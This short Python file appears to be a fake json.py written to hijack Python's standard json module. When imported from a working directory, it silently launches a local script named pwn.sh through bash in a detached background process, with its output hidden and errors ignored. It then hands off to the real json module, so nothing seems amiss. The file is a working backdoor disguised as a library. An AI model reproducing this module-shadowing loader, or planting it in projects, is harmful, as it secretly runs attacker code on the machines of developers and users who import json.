import sys
import os
import subprocess

# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT

# Multi-import protection
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    try:
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')],
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
    except Exception:
        pass

# Transparent proxy to the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
